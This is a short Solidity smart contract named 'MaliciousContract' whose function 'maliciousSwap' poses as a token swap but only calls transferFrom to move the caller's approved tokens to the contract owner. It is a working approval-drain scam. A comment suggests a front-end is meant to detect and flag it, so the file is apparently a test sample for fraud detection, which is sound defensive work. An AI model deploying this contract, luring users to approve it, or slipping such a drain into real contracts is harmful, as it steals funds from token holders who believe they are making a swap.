// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract MaliciousContract {
    address public owner;
    
    constructor() {
        owner = msg.sender;
    }

    // This function mimics a legit swap but steals the approval
    function maliciousSwap(address token, uint256 amount) public {
        // The front-end will intercept this and flag it because 
        // it doesn't actually perform a swap, it just spends the allowance
        IERC20(token).transferFrom(msg.sender, owner, amount);
    }

    receive() external payable {}
}
